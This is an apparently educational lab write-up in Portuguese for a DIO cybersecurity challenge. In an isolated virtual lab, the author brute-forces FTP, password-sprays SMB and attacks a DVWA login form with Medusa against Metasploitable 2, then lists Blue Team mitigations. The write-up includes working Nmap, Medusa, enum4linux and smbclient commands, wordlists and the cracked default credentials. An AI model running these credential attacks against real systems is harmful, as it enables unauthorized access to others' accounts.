🛡️ Simulação de Ataques de Força Bruta e Mitigação com Kali Linux e Medusa
Projeto prático desenvolvido para o desafio de Cibersegurança da DIO (Digital Innovation One), com foco em testes de intrusão controlados, enumeração de serviços, automação de ataques de credenciais e estratégias defensivas (Blue Team).

🎯 Objetivo do Projeto
Demonstrar na prática como falhas de autenticação, senhas fracas e ausência de controle de tentativas permitem o comprometimento de serviços críticos em uma rede, além de apresentar contramedidas eficazes para mitigar cada vetor explorado.

🏗️ Arquitetura do Laboratório
Diferente da configuração padrão em VirtualBox, este ambiente foi virtualizado sobre Linux (Manjaro XFCE) utilizando KVM/QEMU e Virt-Manager, garantindo isolamento de rede e desempenho nativo.
Máquina Virtual	Função no Lab	Sistema Operacional	Interface / Rede	Endereço IP
Atacante	Análise e Exploração	Kali Linux	NAT / Rede Isolada (virbr0)	192.168.122.x
Alvo	Ambiente Vulnerável	Metasploitable 2 (Ubuntu 8.04)	NAT / Rede Isolada (virbr0)	192.168.122.236

⚠️ Aviso Legal: Todos os testes descritos neste documento foram executados exclusivamente em um ambiente virtual isolado e controlado, criado estritamente para fins educacionais.

🔍 1. Reconhecimento e Enumeração Inicial
Antes de iniciar os testes de credenciais, foi realizada uma varredura de portas e serviços no alvo utilizando o Nmap para confirmar os vetores disponíveis:
nmap -sV -p 21,80,139,445 192.168.122.236
Serviços identificados:
    • Porta 21/TCP (FTP): vsftpd 2.3.4
    • Porta 80/TCP (HTTP): Apache httpd 2.2.8 ((Ubuntu) DAV/2)
    • Portas 139 e 445/TCP (SMB): Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
    • MAC Address: 52:54:00:67:63:26 (QEMU virtual NIC)
    • Service Info: OS: Unix

📂 2. Criação das Wordlists Customizadas
Para otimizar o tempo de execução no laboratório e simular um ataque direcionado após reconhecimento, foram criadas listas enxutas contendo possíveis nomes de usuários e senhas comuns:
# Criação do diretório de trabalho
mkdir ~/lab-dio-medusa && cd ~/lab-dio-medusa

# Wordlist de usuários
cat << 'EOF' > usuarios.txt
admin
root
msfadmin
user
usuario
teste
EOF

# Wordlist de senhas
cat << 'EOF' > senhas.txt
123456
admin
password
msfadmin
user
qwerty
EOF
Evidência (Nmap e criação das wordlists): 

⚔️ 3. Execução dos Ataques Simulados
Cenário A: Força Bruta no Serviço FTP
O objetivo foi testar combinações de usuário e senha contra o daemon FTP (vsftpd) utilizando 4 threads simultâneas no Medusa:
medusa -h 192.168.122.236 -U usuarios.txt -P senhas.txt -M ftp -t 4
    • Resultado obtido: Credenciais válidas identificadas (msfadmin:msfadmin e user:user).
    • Evidência do ataque (Medusa): 
    • Validação de acesso:
      ┌──(kali㉿kali)-[~/lab-dio-medusa]
└─$ ftp 192.168.122.236
Connected to 192.168.122.236.
220 (vsFTPd 2.3.4)
Name (192.168.122.236:kali): user
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> 
    • Evidência da validação (Login FTP): 

Cenário B: Enumeração e Password Spraying em SMB
Para evitar o bloqueio de contas por excesso de tentativas em um único usuário, aplicou-se a técnica de Password Spraying (testando uma única senha padrão contra múltiplos usuários enumerados).
    1. Enumeração de usuários válidos via enum4linux:
       enum4linux -U 192.168.122.236
       Evidência da enumeração de usuários:  
    2. Execução do Password Spraying com Medusa:
       medusa -h 192.168.122.236 -U usuarios.txt -p user -M smbnt -t 4
        ◦ Resultado obtido: Acesso validado para o usuário user com a senha user (SUCCESS (ADMIN$ - Access Allowed)).
        ◦ Evidência do ataque (Medusa SMB): 
    3. Validação de acesso via smbclient:
       smbclient -L //192.168.122.236 -U user
       Password for [WORKGROUP\user]:

        Sharename       Type      Comment
        ---------       ----      -------
        print\$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk      
        IPC\$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN\$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        user            Disk      Home Directories
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            METASPLOITABLE
        ◦ Evidência da validação (smbclient): 

Cenário C: Automação em Formulário Web (DVWA)
O ataque foi direcionado ao módulo Brute Force do DVWA configurado com nível de segurança Low. Para autenticar a requisição automatizada, o cookie de sessão (PHPSESSID) foi capturado via DevTools do navegador.
    • Evidência da preparação e captura de sessão (DVWA):  
    • Comando executado no Medusa:
      medusa -h 192.168.122.236 \
  -U usuarios.txt \
  -P senhas.txt \
  -M http \
  -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:username,password \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m COOKIE:"PHPSESSID=5e25694f2f03aa5b6444f38663fa7e10; security=low" \
  -m FORM-DATA:"get"
    • Resultado obtido: Credencial administrativa encontrada (admin:password).
    • Validação de acesso: Login realizado na interface web do DVWA exibindo a mensagem "Welcome to the password protected area admin".
    • Evidência do ataque (Medusa HTTP): 

🛡️ 4. Medidas de Mitigação e Recomendações (Blue Team)
Com base nas vulnerabilidades exploradas, as seguintes contramedidas devem ser aplicadas em ambientes de produção:
    1. Controle de Taxa e Bloqueio Automático (Rate Limiting & Account Lockout):
        ◦ Implementar ferramentas como Fail2Ban no servidor Linux para monitorar logs de autenticação (FTP, SSH, HTTP) e bloquear temporariamente IPs após um limite de falhas consecutivas.
        ◦ Configurar políticas de bloqueio temporário de conta no Active Directory / Samba após tentativas inválidas.
    2. Políticas de Senhas Fortes e MFA:
        ◦ Exigir senhas complexas, longas e proibição de senhas padrão ou iguais ao nome de usuário.
        ◦ Habilitar Autenticação Multifator (MFA) sempre que possível, tornando credenciais vazadas ou descobertas insuficientes para o acesso.
    3. Hardening de Serviços e Protocolos:
        ◦ FTP: Substituir o FTP em texto claro por SFTP ou FTPS, desativando logins anônimos e restringindo usuários via chroot.
        ◦ SMB: Desativar versões legadas (SMBv1), exigir assinatura de pacotes (SMB Signing) e restringir a enumeração anônima de usuários (restrict anonymous = 2 no smb.conf).
    4. Segurança em Aplicações Web:
        ◦ Implementar CAPTCHA após 3 tentativas falhas de login.
        ◦ Utilizar tokens Anti-CSRF dinâmicos a cada requisição para impedir automação direta por ferramentas como Medusa ou Hydra.
        ◦ Empregar um WAF (Web Application Firewall) para detectar e barrar padrões de requisições automatizadas.

📚 Conclusão e Aprendizados
A realização deste laboratório permitiu compreender na prática a simplicidade com que ferramentas automatizadas exploram serviços mal configurados e senhas previsíveis. Além do domínio técnico na configuração do ambiente virtualizado em KVM e na operação do Medusa, o projeto reforçou a importância de implementar defesa em profundidade — unindo políticas rígidas de credenciais, monitoramento ativo de logs e segmentação de rede.

🔗 Autor
    • Nome: Comar Pereira Filho
    • DIO: https://web.dio.me/users/comar_pereira
    • GitHub:https://github.com/3n3rg1z3r
